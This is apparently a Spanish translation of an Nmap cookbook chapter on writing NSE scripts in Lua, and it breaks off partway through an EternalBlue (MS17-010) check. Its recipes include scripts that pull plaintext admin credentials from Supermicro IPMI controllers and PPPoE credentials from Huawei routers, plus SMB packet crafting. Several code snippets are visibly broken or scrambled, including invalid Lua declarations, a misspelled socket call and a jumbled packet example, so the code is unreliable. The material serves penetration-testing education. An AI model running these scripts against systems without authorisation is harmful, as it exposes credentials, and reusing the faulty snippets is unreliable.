# Capítulo 13: Escribiendo tus propios scripts NSE

[← Capítulo 12](12%20-%20Cap%C3%ADtulo%2012%20-%20Generaci%C3%B3n%20de%20informes%20de%20escaneo.md) | [Índice general](00%20-%20%C3%8Dndice%20general.md) | [Capítulo 14 →](14%20-%20Cap%C3%ADtulo%2014%20-%20Explotaci%C3%B3n%20de%20vulnerabilidades%20con%20NSE.md)

En este capítulo cubriremos las siguientes recetas para que comiences a escribir scripts del motor de scripting de Nmap (NSE, *Nmap Scripting Engine*):

- Realización de peticiones HTTP para identificar controladores Supermicro IPMI/BMC vulnerables
- Envío de *payloads* UDP mediante sockets NSE
- Generación de informes de vulnerabilidades en scripts NSE
- Explotación de una vulnerabilidad SMB
- Escritura de scripts de auditoría de contraseñas por fuerza bruta
- Rastreo (*crawling*) de servidores web para detectar vulnerabilidades
- Trabajo con hilos NSE, variables de condición y *mutexes* en NSE
- Escritura de una nueva biblioteca NSE en Lua
- Escritura de una nueva biblioteca NSE en C/C++
- Preparación de tus scripts para su envío

NSE se introdujo en 2007 en la versión 4.5 y amplió su funcionalidad a un nivel completamente nuevo utilizando la información recopilada durante un escaneo de red y realizando tareas adicionales impulsadas por el lenguaje de scripting **Lua**. Esta característica se ha convertido en todo un arsenal por sí sola, con más de 600 scripts distribuidos oficialmente con Nmap.

Lua es un lenguaje de scripting que actualmente se utiliza en otros proyectos importantes, como **Wireshark**, **Suricata**, **Snort** e incluso **Adobe Photoshop**, por muchas y muy buenas razones, pero principalmente porque es muy ligero y extensible. Como desarrollador de NSE, mi experiencia con Lua ha sido muy positiva. El lenguaje es muy potente y flexible, pero con una sintaxis clara y fácil de aprender. Dado que la programación en Lua es todo un tema por sí mismo, consulta el *Apéndice E*, *Introducción a Lua*, y si necesitas profundizar más, lee el manual de referencia oficial en <http://www.lua.org/manual/5.3/>.

> [!important] Nota importante
> NSE utiliza actualmente Lua 5.3, aunque esto puede cambiar en el futuro.

Para entender exactamente cómo funciona, veamos la información disponible para los desarrolladores. Cada script NSE recibe dos argumentos: una tabla `host` y una tabla `port`. Estas contienen la información recopilada durante las fases de descubrimiento o escaneo de puertos, y existen campos de información que solo se rellenan si se habilitan ciertas opciones de Nmap. Por ejemplo, habitualmente podemos encontrar los siguientes campos:

- `host.os`: tabla con un arreglo de coincidencias de sistema operativo (requiere el flag `-O`).
- `host.ip`: dirección IP objetivo.
- `host.name`: devuelve la entrada DNS inversa si está disponible.

Por otro lado, la tabla `port` puede contener lo siguiente:

- `port.number`: número de puerto
- `port.protocol`: protocolo del puerto
- `port.service`: nombre del servicio
- `port.version`: versión del servicio
- `port.state`: estado del puerto

  > [!important] Nota importante
  > Para consultar la lista completa de campos, visita http://nmap.org/book/nse-api.html#nse-api-arguments.

Cada dato que Nmap puede recopilar está disponible a través de la interfaz de **Nmap Scripting Engine**. La combinación de flexibilidad e información proporcionada por NSE permite a los *penetration testers* y administradores de sistemas ahorrar mucho tiempo de desarrollo al escribir scripts para automatizar tareas.

La comunidad detrás de Nmap es increíble y muy colaborativa. Puedo decir por experiencia que se encuentran entre las personas más apasionadas de la comunidad *open source*. Constantemente se añaden nuevos scripts y bibliotecas, y esta es la razón por la que los *penetration testers* necesitan mantener la última instantánea de desarrollo en su arsenal.

En honor a la charla de *David Fifield* y *Fyodor* presentando NSE en *DEF CON 2010*, donde escribieron un script para detectar **cámaras web httpd** vulnerables, comenzaremos escribiendo nuestro propio script NSE para detectar controladores Supermicro IPMI/BMC vulnerables; no se trata exactamente de una cámara web, pero ambos pueden verse comprometidos con una sola petición.

En este capítulo también aprenderás a escribir scripts NSE que realizan auditorías de contraseñas por fuerza bruta y utilizan la biblioteca de rastreo HTTP para automatizar comprobaciones de seguridad. Hablaremos de scripts que manejan sockets NSE y paquetes sin procesar (*raw packets*) para explotar vulnerabilidades. Cubriremos algunas de las bibliotecas NSE que nos permiten llevar a cabo tareas comunes, como lanzar peticiones HTTP, comunicarnos con servidores SMB, gestionar credenciales encontradas e informar vulnerabilidades a los usuarios.

NSE evoluciona rápido, y la biblioteca de scripts crece aún más rápido. Debido al espacio limitado, es imposible cubrir todos los excelentes scripts y bibliotecas NSE que ya tiene este proyecto, pero te invito a visitar mi sitio web, <http://calderonpale.com>, donde publicaré recetas adicionales y ejemplos de scripts en el futuro.

Espero que, tras leer las recetas que he seleccionado para ti, comprendas cómo utilizar todas las herramientas necesarias para abordar tareas más exigentes. Haz del modo de depuración tu aliado (`-d[1-9]`) y, por supuesto, no olvides contribuir a este fantástico proyecto enviando tus scripts o parches a <http://insecure.org/>.

Si es la primera vez que escribes un script, te recomiendo descargar y estudiar la estructura general y los campos necesarios de un script. Subí la plantilla que utilizo, a la cual puedes acceder en <https://github.com/cldrn/nmap-nse-scripts/blob/master/nse-script-template.nse>.

> [!important] Nota importante
> *Ron Bowes* también escribió una plantilla muy detallada para scripts NSE en http://nmap.org/svn/docs/sample-script.nse. Y finalmente, la documentación completa del formato de scripts NSE se puede encontrar en línea en http://nmap.org/book/nse-script-format.html.

## Realización de peticiones HTTP para identificar controladores Supermicro IPMI/BMC vulnerables

NSE cuenta con una biblioteca para gestionar peticiones y otras funciones comunes de un cliente HTTP. Con la biblioteca `http` de NSE, los desarrolladores pueden llevar a cabo numerosas tareas, desde la recopilación de información hasta la evaluación de vulnerabilidades en aplicaciones web.

Esta receta te mostrará cómo utilizar la biblioteca `http` de NSE para enviar una petición HTTP con el fin de identificar controladores Supermicro IPMI/BMC vulnerables.

### Cómo hacerlo...

Algunos controladores Supermicro IPMI/BMC permiten el acceso sin autenticación a un archivo de configuración (`/PSBlock`) que almacena credenciales administrativas en texto plano. Escribamos un script NSE sencillo para detectar estos controladores vulnerables.

Por ahora, ignoremos las etiquetas de documentación y mantengámoslo simple:

1. Crea el archivo `supermicro-psblock.nse` y comienza rellenando los campos de información básica del script NSE:

   ```lua
   description = [[
   Attempts to download an unprotected configuration file containing plain-text user credentials in vulnerable Supermicro Onboard IPMI controllers.
   The script connects to port 49152 and issues a request for "/PSBlock" to download the file. This configuration file contains users with their passwords in plain text.
   ]]
   categories = {"exploit","vuln"}
   ```
2. Cargamos las bibliotecas que vamos a necesitar:

   ```lua
   local http = require "http"
   local shortport = require "shortport"
   local stdnse = require "stdnse"
   ```
3. A continuación, definimos nuestra regla de ejecución. Utilizamos la función `shortport.portnumber` de NSE para indicar a Nmap que ejecute el script cuando el puerto TCP `49152` esté abierto:

   ```text
   portrule = shortport.portnumber(49152, "tcp")
   ```
4. Y finalmente, nuestra función principal enviará una petición HTTP a `/PSBlock` y comprobará el código de estado y la longitud del cuerpo:

   ```lua
   action = function(host, port)
     local open_session = http.get(host.ip, port, "/PSBlock")
     if open_session and open_session.status ==200 and
       string.len(open_session.body)>200 then stdnse.debug(1, "/PSBlock returned status 200.")
     return "Vulnerable controller. Exposed configuration file."
   end
   ```
5. Ahora solo tienes que ejecutar el script NSE contra tu objetivo:

   ```bash
   $ nmap -p 49152 --script ./supermicro-psblock.nse <target>
   ```
6. Si lanzas este script contra un controlador IPMI/BMC vulnerable, verás la siguiente salida:

   ```text
   PORT  STATE SERVICE REASON
   49152/tcp open   http  syn-ack
   |_supermicro-psblock: Vulnerable controller. Exposed configuration file.
   ```

   > [!important] Nota importante
   > El script completo con etiquetas de documentación se puede descargar desde https://nmap.org/nsedoc/scripts/supermicro-ipmi-conf.html.

### Cómo funciona...

En el script `supermicro-psblock.nse`, definimos la regla de ejecución con la función `shortport.portnumber`:

```text
portrule = shortport.portnumber(49152, "tcp")
```

La biblioteca `http` de NSE dispone de métodos como `http.head()`, `http.get()` y `http.post()`, que corresponden a los métodos HTTP habituales `HEAD`, `GET` y `POST`, respectivamente, pero también cuenta con un método genérico llamado `http.generic_request()` para ofrecer mayor flexibilidad a los desarrolladores que deseen probar verbos HTTP menos comunes.

En el script `supermicro-psblock`, utilizamos la función `http.get()` para recuperar la `URI` `/PSBlock`:

```lua
local open_session = http.get(host.ip, port, "/PSBlock")
```

La función `http.get()` devuelve una tabla que contiene la siguiente información de respuesta:

- `status-line`: contiene la línea de estado devuelta. Por ejemplo, `HTTP/1.1 404 Not Found`.
- `status`: contiene el código de estado devuelto por el servidor web.
- `body`: contiene el cuerpo de la respuesta.
- `cookies`: tabla de *cookies* establecidas por el servidor web.
- `header`: tabla asociativa donde se almacenan las cabeceras devueltas. El nombre de la cabecera se utiliza como índice. Por ejemplo, `header["server"]` contiene el campo `Server` devuelto por el servidor web.
- `rawheader`: arreglo numerado de cabeceras en el mismo orden en que fueron enviadas por el servidor web.
- `location`: lista de redirecciones HTTP seguidas.

La biblioteca `stdnse` de NSE también se utiliza en el script `supermicro-psblock.nse`. Esta biblioteca es una colección de funciones diversas que resultan muy útiles al escribir scripts NSE. El script emplea la función `stdnse.debug()` para imprimir mensajes de depuración:

```text
stdnse.debug(<debug level required>, <format string>, arg1, arg2...)
```

> [!important] Nota importante
> La documentación completa de estas bibliotecas se puede encontrar en <http://nmap.org/nsedoc/lib/http.html> y http://nmap.org/nsedoc/lib/stdnse.html.

### Hay más...

Algunos servidores web no devuelven respuestas con el código de estado `404` habitual cuando una página no existe y, en su lugar, devuelven el código de estado `200` en todo momento. Este es un aspecto que a menudo se pasa por alto; ten en cuenta que un código `200` no significa necesariamente que la URI exista, a fin de evitar falsos positivos en nuestros scripts. Las funciones `http.identify_404()` y `http.page_exists()` se crearon para identificar si un servidor devuelve respuestas `404` normales y si una página determinada existe:

```lua
local status_404, req_404, page_404 = http.identify_404
(host, port)
```

Si la función `http.identify_404(host, port)` tuvo éxito, podemos utilizar `http.page_exists()`:

```lua
if http.page_exists(data, req_404, page_404, uri, true) then   stdnse.print_debug(1, "Page exists! → %s", uri)
end
```

Para obtener más información sobre la depuración de la ejecución de scripts NSE, consulta el *Apéndice C*, *Depuración de NSE*.

#### Configuración programática del agente de usuario (*user agent*)

Algunos productos de filtrado de paquetes bloquean las peticiones que utilizan el agente de usuario HTTP predeterminado de Nmap. Puedes usar un valor diferente de agente de usuario estableciendo el argumento `http.useragent`:

```bash
$ nmap -p80 --script http-sqli-finder --script-args http.useragent="Mozilla 42" <target>
```

Para establecer el agente de usuario en tu script NSE, puedes pasar el campo `header` de la siguiente manera:

```text
options = {header={}}
options['header']['User-Agent'] = "Mozilla/9.1 (compatible; Windows NT 5.0 build 1420;)"
local req = http.get(host, port, uri, options)
```

Ambos métodos mostrados anteriormente tienen el mismo efecto. La ventaja de usar el segundo es que solo necesitas realizar el cambio una vez.

#### *Pipelining* HTTP

Algunas configuraciones de servidores web admiten la encapsulación de más de una petición HTTP en un solo paquete. Esto puede acelerar la ejecución de un script HTTP de NSE, y se recomienda utilizarlo si el servidor web lo admite. De forma predeterminada, la biblioteca `http` de NSE intenta encadenar (*pipeline*) 40 peticiones y ajusta automáticamente ese número según las condiciones de la red y la presencia de la cabecera `Keep-Alive`.

Los usuarios deberán establecer el argumento de script `http.pipeline` para ajustar este valor:

```bash
$ nmap -p80 --script http-methods --script-args http.pipeline=25 <target>
```

Para implementar *pipelining* HTTP en tus scripts NSE, utiliza las funciones `http.pipeline_add()` y `http.pipeline()`. Primero, inicializa una variable que almacenará las peticiones:

```lua
local reqs = nil
```

Luego, añade peticiones al *pipeline* con `http.pipeline_add()`:

```text
reqs = http.pipeline_add('/Trace.axd', nil, reqs)
reqs = http.pipeline_add('/trace.axd', nil, reqs)
reqs = http.pipeline_add('/Web.config.old', nil, reqs)
```

Cuando hayas terminado de añadir peticiones, ejecuta la cola de peticiones con `http.pipeline()`:

```lua
local results = http.pipeline (target, 80, reqs)
```

La variable `results` contendrá el número de objetos de respuesta añadidos a la cola de peticiones HTTP. Para acceder a ellos, simplemente puedes iterar sobre el objeto:

```lua
for i, req in pairs(results) do
  stdnse.print_debug(1, "Request #%d returned status %d", I, req.status)
end
```

Procura utilizar *pipelines* HTTP siempre que sea posible para acelerar la ejecución de tus scripts HTTP.

## Envío de *payloads* UDP mediante sockets NSE

NSE ofrece una biblioteca robusta para gestionar operaciones de E/S de red al proporcionar una interfaz hacia **Nsock**. Nsock es la biblioteca optimizada de sockets paralelos de Nmap, y su flexibilidad permite a los desarrolladores manipular paquetes sin procesar (*raw packets*) y decidir si utilizan operaciones de E/S de red bloqueantes o no bloqueantes.

Esta receta recorrerá el proceso de escritura de un script NSE que lee un *payload* desde un archivo y envía un paquete UDP para explotar una vulnerabilidad en los routers Huawei HG5xx.

### Cómo hacerlo...

Los routers **Huawei HG5xx** revelan información sensible cuando reciben un paquete especial en el puerto UDP `43690`. Esta vulnerabilidad me llamó la atención porque se trata de un dispositivo muy popular, funcionaba de forma remota y permite recuperar información interesante como credenciales PPPoE, la dirección MAC y las versiones exactas de software y firmware.

Escribamos un script sencillo para explotar estos dispositivos:

1. Para comenzar, crea el archivo `huawei-hg5xx-udpinfo.nse` y define las etiquetas de información obligatorias:

   ```text
   description=[[
   Tries to obtain the PPPoE credentials, MAC address, firmware version and IP information of the aDSL modems
   Huawei Echolife 520, 520b, 530 and possibly others by exploiting an information disclosure vulnerability via UDP.
   References:
   *    http://www.hakim.ws/huawei/HG520_udpinfo.tar.gz
   *    http://websec.ca/advisories/view/Huawei-HG520c-3.10.18.x- information-disclosure
   ]]
   ```
2. Carga las bibliotecas necesarias:

   ```lua
   local "stdnse" = require "stdnse"
   local "io" = require "io"
   local "shortport" = require "shortport"
   ```
3. Define la regla de ejecución:

   ```text
   portrule = shortport.portnumber(43690, "udp", {"open", "open|filtered","filtered"})
   ```
4. Crea una función para cargar el *payload* UDP desde un archivo:

   ```lua
   load_udp_payload = function()
   local payload_l = nmap.fetchfile(PAYLOAD_LOCATION)
   if (not(payload_l)) then
     stdnse.debug(1, "%s:Couldn't locate payload %s", SCRIPT_NAME, PAYLOAD_LOCATION)
   return end
   local payload_h = io.open(payload_l, "rb")
   local payload = payload_h:read("*a")
   if (not(payload)) then
     stdnse.debug(1, "%s:Couldn't load payload %s", SCRIPT_NAME, payload_l)
     if nmap.verbosity()>=2 then
       return "[Error] Couldn't load payload" end
     return
   end
   payload_h:flush()
   payload_h:close()
   return payload
   end
   ```
5. Crea una función para iniciar un socket NSE y enviar el paquete UDP especial:

   ```lua
   send_udp_payload = function(ip, timeout, payload)
   local data
   stdnse.debug(2, "%s:Sending UDP payload", SCRIPT_NAME)
   local socket = nmap.new_socket("udp") socket:set_timeout(tonumber(timeout))
   local status = socket:connect(ip, HUAWEI_UDP_PORT,"udp")
   if (not(status)) then return end
   status = socket:send(payload)
   if (not(status)) then return end
   status, data = socket:receive()
   if (not(status)) then socket:close() return end
   socket:close()
   return data
   end
   ```
6. Añade el método principal, que cargará y enviará el *payload* UDP:

   ```lua
   action = function(host, port)
   local timeout = stdnse.get_script_args (SCRIPT_NAME..".timeout") or 3000
   local payload = load_udp_payload()
   local response = send_udp_payload(host.ip, timeout, payload)
   if response then   return parse_resp(response) end
   end
   ```
7. Puedes ejecutar el script final con el siguiente comando:

   ```bash
   # nmap -sU -p43690 --script huawei-hg5xx-udpinfo <target>
   ```
8. Un dispositivo vulnerable devolverá la siguiente salida:

   ```text
   PORT  STATE SERVICE REASON
   -- 43690/udp open|filtered unknown no-response
   -- |_huawei5xx-udp-info: |\x10||||||||<Firmware version>|||||||||||||||||||||||||||||||<MAC addr>|||<Software version>||||||||||||||||||||||||||||||||||||||||||||| <local ip>|||||||||||||||||||<remote ip>||||||||||||||||||<model>|||||||||||||||<pppoe user>||||||||||||||||||||||||||||||||||||||||||||||||||||||||||||||
   |||||||||||||||||||||||||||||<pppoe password>
   ```

### Cómo funciona...

Nuestro script `huawei-hg5xx-udpinfo` definió la regla de ejecución con el alias `shortport.portnumber(ports, protos, states)`. Nuestro script se ejecutará si el puerto UDP `43690` está en estado `open`, `open|filtered` o `filtered`, y definimos esto mediante la función `portnumber()` de la siguiente manera:

```text
portrule = shortport.portnumber(43690, "udp", {"open", "open|filtered","filtered"})
```

Puedes leer argumentos de scripts NSE de distintas maneras, pero la función recomendada es `stdnse.get_script_args()`. Esta permite asignaciones múltiples y admite una asignación abreviada en la que no tienes que escribir el nombre del script antes del nombre del argumento:

```lua
local timeout = stdnse.get_script_args(SCRIPT_NAME..".timeout") or 3000
```

Los sockets NSE se gestionan mediante la biblioteca `nmap` de NSE. Para crear un socket NSE, utiliza la función `nmap.new_socket()`, y para conectarte a este socket, usa `connect()`:

```lua
local socket = nmap.new_socket("udp") socket:set_timeout(tonumber(timeout))
local status = socket:connect(ip, HUAWEI_UDP_PORT, "udp")
```

Enviamos nuestro *payload* UDP de la siguiente manera:

```text
status = socket:send(payload)
```

Luego leemos la respuesta del socket NSE y obtenemos el estado y los datos:

```text
status, data = socket:receive()
```

Como siempre, debemos cerrar los sockets cuando hayamos terminado utilizando la función `close()`:

```lua
local socket = nmap.net_socket("udp")
...
socket:close()
```

Ahora podemos procesar los datos recibidos. En este caso, reemplazaré los caracteres nulos por una salida más fácil de leer. Podemos sustituir globalmente todos los caracteres nulos con ayuda de `gsub()`:

```text
return data:gsub("%z", "|")
```

Puedes descargar el script completo desde <https://github.com/cldrn/nmap-nse-scripts/blob/master/scripts/huawei5xx-udp-info.nse>.

### Hay más...

El script `huawei-hg5xx-udp-info` utiliza un estilo de conexión estándar en el que se crea un socket, se establece la conexión, se envían y/o reciben datos y se cierra la conexión.

Si necesitas más control, la biblioteca `nmap` también admite la lectura y escritura de paquetes sin procesar (*raw packets*). El motor de scripting utiliza un *wrapper* de `libpcap` a través de Nsock para leer *raw packets* y puede enviarlos tanto en la capa Ethernet como en la capa IP.

Al leer *raw packets*, deberás abrir el dispositivo de captura y registrar un *listener* que procesará los paquetes a medida que lleguen. Las funciones `pcap_open()`, `pcap_receive()` y `pcap_close()` corresponden a abrir un dispositivo de captura, recibir paquetes y cerrar el *listener*. Te recomiendo revisar los scripts sniffer-detect (<http://nmap.org/nsedoc/scripts/sniffer-detect.html>), firewalk (<http://nmap.org/svn/scripts/firewalk.nse>) e ipidseq (http://nmap.org/svn/scripts/ipidseq.nse) para ver ejemplos de cómo usar estas funciones.

Si necesitas enviar *raw packets*, crea un objeto `dnet` con `nmap.new_dnet()` y, según la capa, IP o Ethernet, utiliza los métodos `ip_open()` o `ethernet_open()` para abrir una conexión. Para enviar los *raw packets*, usa las funciones `ip_send()` o `ethernet_send()` según corresponda. Los siguientes fragmentos del script `ipidseq.nse` ilustran el procedimiento:

```lua
local genericpkt = function(host, port)
local pkt = stdnse.fromhex("
"4500 002c 55d1 0000 8006 0000 0000 0000" ..
"0000 0000 0000 0000 0000 0000 0000 0000" ..
"6002 0c00 0000 0000 0204 05b4"
 end
...

)
local tcp = packet.Packet:new(pkt, pkt:len()) tcp:ip_set_bin_src(host.bin_ip_src)
tcp:ip_set_bin_dst(host.bin_ip)
tcp:tcp_set_dport(port)
updatepkt(tcp)
return tcp

local sock = nmap.new_dnet()
try(sock:ip_open())
try(sock:ip_send(tcp.buf))
sock:ip_close()
```

Te animo a leer la documentación completa de estas bibliotecas en <https://nmap.org/nsedoc/lib/nmap.html>. Si estás trabajando con *raw packets*, la biblioteca `packet` también te será de gran ayuda (<http://nmap.org/nsedoc/lib/packet.html>).

Para obtener más información sobre la depuración de la ejecución de scripts NSE, consulta el *Apéndice C*, *Depuración de NSE*.

## Generación de informes de vulnerabilidades en scripts NSE

NSE es ideal para detectar vulnerabilidades y, por esta razón, ya existen varios scripts de explotación incluidos con Nmap. No hace mucho tiempo, cada desarrollador utilizaba su propio criterio sobre qué salida incluir al informar estas vulnerabilidades. Para resolver este problema y unificar el formato de salida y la cantidad de información proporcionada, se introdujo una nueva biblioteca NSE.

Esta receta te enseñará cómo generar informes de vulnerabilidades en tus scripts NSE con la biblioteca `vulns`.

### Cómo hacerlo...

La forma correcta de informar vulnerabilidades en NSE es mediante la biblioteca `vulns`. Revisemos el proceso para informar una vulnerabilidad:

1. Carga la biblioteca `vulns` en tu script:

   ```lua
   local vulns = require "vulns"
   ```
2. Crea una tabla de objeto `vuln`. Presta especial atención al campo `state`:

   ```lua
   local vuln = {
    title = "<TITLE GOES HERE>",
    state = vulns.STATE.NOT_VULN,
    references = {"<URL1>", "URL2"},
    description = [[<DESCRIPTION GOES HERE> ]],
    IDS = {CVE = "<CVE ID>", BID = "BID ID"},
    risk_factor = "High/Medium/Low"
   }
   ```
3. Crea un objeto `report` e informa la vulnerabilidad:

   ```lua
   local vuln_report = new vulns.Report:new(SCRIPT_NAME, host, port)
   return vuln_report:make_output(vuln)
   ```
4. Si el estado se establece como vulnerable, Nmap incluirá un informe de vulnerabilidad similar al siguiente:

   ```text
   PORT  STATE SERVICE REASON
   80/tcp open    http  syn-ack http-vuln-cve2012-1823:
   VULNERABLE:
   PHP-CGI Remote code execution and source code disclosure
   State: VULNERABLE (Exploitable) IDs:  CVE:2012-1823
   Description:
   According to PHP's website, "PHP is a widely-used general-purpose
   scripting language that is especially suited for Web development and
   can be embedded into HTML." When PHP is used in a CGI-based setup
   (such as Apache's mod_cgid), the php-cgi receives a processed query
   string parameter as command line arguments which allows command-line
   switches, such as -s, -d or -c to be passed to the php-cgi binary,
   which can be exploited to disclose source code and obtain arbitrary
   code execution.
   Disclosure date: 2012-05-3
   Extra information:
   Proof of Concept:
   /index.php?-s
   References:
   http://eindbazen.net/2012/05/php-cgi-advisory-cve- 2012-1823/
   http://cve.mitre.org/cgi- bin/cvename.cgi?name=2012-1823
   http://ompldr.org/vZGxxaQ
   ```

### Cómo funciona...

La biblioteca `vulns` fue introducida por *Djalal Harouni* y *Henri Doreau* para unificar la salida devuelta por los scripts NSE que realizan comprobaciones de vulnerabilidades. Esta biblioteca también lleva un registro de las comprobaciones de seguridad realizadas, una característica útil para los usuarios que deseen listar las comprobaciones ejecutadas incluso si el objetivo no era vulnerable.

La tabla de vulnerabilidad puede contener los siguientes campos:

- `title`: esta cadena indica el título de la vulnerabilidad. Este campo es obligatorio.
- `state`: este campo indica los diferentes estados posibles de la comprobación de vulnerabilidad. Este campo es obligatorio. Consulta la tabla `vulns.STATE` para ver todos los valores posibles.
- `IDS`: el campo que almacena los identificadores CVE y BID. Se utiliza para generar automáticamente las URL de los avisos de seguridad.
- `risk_factor`: esta cadena indica el factor de riesgo: high/medium/low.
- `scores`: este campo almacena las puntuaciones CVSS y CVSSv2.
- `description`: esta es la descripción de la vulnerabilidad.
- `dates`: este es el campo de fechas relevantes para esta vulnerabilidad.
- `check_results`: esta es la cadena o lista de cadenas utilizada para almacenar los resultados devueltos.
- `exploit_results`: esta es la cadena o lista de cadenas utilizada para almacenar los resultados de la explotación.
- `extra_info`: esta es la cadena o lista de cadenas utilizada para almacenar información adicional.
- `references`: esta es la lista de URI que se incluirán como referencias. La biblioteca generará automáticamente las URI para los enlaces CVE y BID si se definió la tabla IDS.

Primero, creamos una tabla que contiene toda la información de la vulnerabilidad:

```lua
local vuln = { title = "<TITLE GOES HERE>", state = vulns.STATE.NOT_VULN, ... }
```

Para informar de vuelta a los usuarios, necesitamos un objeto de informe:

```lua
local vuln_report = new vulns.Report:new(SCRIPT_NAME, host, port)
```

La última función que debes usar en los scripts NSE que incluyen esta biblioteca es `make_output()`. Esta generará y mostrará el informe si se determinó que el objetivo es vulnerable, o devolverá `nil` si no lo es:

```text
return vuln_report:make_output(vuln)
```

> [!important] Nota importante
> Si deseas estudiar más scripts NSE que utilizan esta biblioteca, visita <http://nmap.org/nsedoc/categories/vuln.html>.

### Hay más...

Puedes indicar a Nmap que informe todas las comprobaciones de vulnerabilidades realizadas utilizando el argumento de biblioteca `vulns.showall`:

```bash
# nmap -sV --script vuln --script-args vulns.showall <target>
```

Se mostrará una lista de todas las comprobaciones de vulnerabilidades:

```text
| http-vuln-cve2011-3192:
|    VULNERABLE:
|    Apache byterange filter DoS
|    State: VULNERABLE
|    IDs:  CVE:CVE-2011-3192    OSVDB:74721
|    Description:
|    The Apache web server is vulnerable to a denial of service attack when numerous
|    overlapping byte ranges are requested.
|    Disclosure date: 2011-08-19
|    References:
|    http://nessus.org/plugins/index.php?view=single&id=55976
|    http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2011-3192
|    http://osvdb.org/74721
|_   http://seclists.org/fulldisclosure/2011/Aug/175
| http-vuln-cve2011-3368:
|    NOT VULNERABLE:
|    Apache mod_proxy Reverse Proxy Security Bypass
|    State: NOT VULNERABLE
|    IDs:   CVE:CVE-2011-3368   OSVDB:76079
|    References:
|    http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2011-3368
|_   http://osvdb.org/76079
```

Esta biblioteca también puede combinarse con acciones `pre-rule` y `post-rule` si necesitas mayor flexibilidad. La documentación en línea de la biblioteca `vulns` de NSE se puede encontrar en <http://nmap.org/nsedoc/lib/vulns.html>.

#### Estados de vulnerabilidad de la biblioteca vulns

La biblioteca `vulns` de NSE puede marcar los hosts con un estado de explotabilidad, el cual se utiliza para indicar a NSE si existen ciertas vulnerabilidades en un host.

El siguiente es un fragmento de la biblioteca `vulns` que muestra los estados admitidos y el mensaje de cadena correspondiente utilizado en los informes:

```text
STATE_MSG = {
[STATE.LIKELY_VULN] = 'LIKELY VULNERABLE', [STATE.NOT_VULN] = 'NOT VULNERABLE', [STATE.VULN] = 'VULNERABLE',
[STATE.DoS] = 'VULNERABLE (DoS)', [STATE.EXPLOIT] = 'VULNERABLE (Exploitable)',
[bit.bor(STATE.DoS,STATE.VULN)] = 'VUNERABLE (DoS)', [bit.bor(STATE.EXPLOIT,STATE.VULN)] = 'VULNERABLE (Exploitable)',
}
```

Ten en cuenta que no todos los scripts utilizan internamente la biblioteca `vulns`.

## Explotación de una vulnerabilidad SMB

NSE permite la creación rápida de prototipos de código de prueba de concepto (*proof-of-concept*) para explotar una vulnerabilidad gracias a las sólidas bibliotecas disponibles para protocolos y aplicaciones. SMB ha sido fuertemente atacado en los últimos años debido a la cantidad de vulnerabilidades críticas públicas que salieron a la luz. Dado que Nmap dispone de una biblioteca para SMB, podemos utilizarla para construir paquetes especiales y escribir exploits fácilmente.

Esta receta te enseñará cómo escribir un script de detección de vulnerabilidades para la infame vulnerabilidad SMB conocida como **EternalBlue (MS17-010)**.

### Cómo hacerlo...

1. Comienza escribiendo los campos obligatorios como `description`, `author`, `license` y `categories`, y cargando las bibliotecas necesarias para SMB y otras tareas comunes:

   ```lua
   local nmap = require "nmap"
   local smb = require "smb"
   local vulns = require "vulns"
   local stdnse = require "stdnse"
   local string = require "string"
   ```
2. Crea una función para encapsular el código relacionado con la comprobación de la vulnerabilidad. En esta función, iniciaremos la sesión SMB, nos conectaremos a un recurso compartido (*share*) y enviaremos nuestro comando SMB especialmente diseñado para detectar la vulnerabilidad. En este caso, solo necesitamos crear un paquete personalizado para el comando especial, mientras que la biblioteca SMB se encargará del resto de forma interna. Podemos iniciar una sesión SMB y conectarnos a un recurso compartido con `smb.start_ex()`:

   ```lua
   local function check_ms17010(host, port, sharename)
     local status, smbstate = smb.start_ex(host, true, true, "\\\\".. host.ip .. "\\" .. sharename, nil, nil, nil)
     if not status then
       stdnse.debug1("Could not connect to '%s'", sharename)
       return false, string.format("Could not connect to '%s'", sharename)
     else
       -- Estamos conectados y listos para continuar
   ```
3. Ahora necesitas definir la cabecera del paquete SMB. En la cabecera especificamos el código de operación (*opcode*) del comando y la longitud de los parámetros. En MS17-010, se utiliza la operación `SMB_COM_TRANSACTION` con un valor de `opcode` de `0x25` para provocar una respuesta que difiere entre los sistemas parcheados y los vulnerables:

   ```lua
       local overrides = {}
       local smb_header, smb_params, smb_cmd
       stdnse.debug1("Connected to share '%s'", sharename)
       overrides['parameters_length'] = 0x10
       --El opcode de SMB_COM_TRANSACTION es 0x25
       smb_header = smb.smb_encode_header(smbstate, 0x25, overrides)
   ```
4. Para construir el cuerpo de nuestro mensaje SMB, usamos la función `string.pack()` de la siguiente manera. Presta mucha atención a la estructura del protocolo y a la *endianness* de los mensajes y campos:

   ```text
   smb_params = string.pack(">I2 B I2 I4 I2 B I2",
         0x0,     -- Total Parameter count (2 bytes)
         0x0,     -- Total Data count (2 bytes)
         0xFFFF,  -- Max Parameter count (2 bytes)
         0xFFFF,  -- Max Data count (2 bytes)
         0x0,     -- Max setup Count (1 byte)
         0x0,     -- Reserved (1 byte)
         0x0,     -- Flags (2 bytes)
         0x0,     -- Timeout (4 bytes)
         0x0,     -- Reserved (2 bytes)
         0x0,     -- ParameterCount (2 bytes)
         0x4a00,  -- ParameterOffset (2 bytes)
         0x0,     -- DataCount (2 bytes)
         0x4a00,  -- DataOffset (2 bytes)
         0x02,    -- SetupCount (1 byte)
         0x0,     -- Reserved (1 byte)
         0x2300,  -- PeekNamedPipe opcode
         0x0,     --
         0x0700,  -- BCC (Length of "\PIPE\")
         0x5c50,  -- \P
         0x4950,  -- IP
         0x455c   -- E\
         )
   ```
5. De manera similar, puedes construir el cuerpo del mensaje de otros *opcodes*. Ahora utilizamos `smb_send()` para enviar nuestra cabecera y cuerpo a la sesión SMB que iniciamos:

   ```lua
   local result, err = smb.smb_send(smbstate, smb_header, smb_params, '', overrides)
       if(result == false) then
         stdnse.debug1("There was an error in the SMB_COM_TRANSACTION request")
         return false, err
       end
   ```
6. El estado de respuesta SMB `STATUS_INSUFF_SERVER_RESOURCES` indica que un sistema no está parcheado. Para determinar si un host es vulnerable, buscamos ese código de estado en el mensaje de respuesta SMB. Para leer paquetes SMB, utiliza la función `smb_read()`:

   ```lua
   local result, smb_header, _, _ = smb.smb_read(smbstate)
       if not result then
         stdnse.debug1("Error reading SMB response: %s", smb_header)
         -- puede ocurrir un error si un (H)IPS restablece la conexión
         return false, smb_header
       end
   ```
7. Lo último por hacer es analizar (*parse*) la respuesta y compararla para detectar el código de estado correspondiente a `STATUS_INSUFF_SERVER_RESOURCES`:

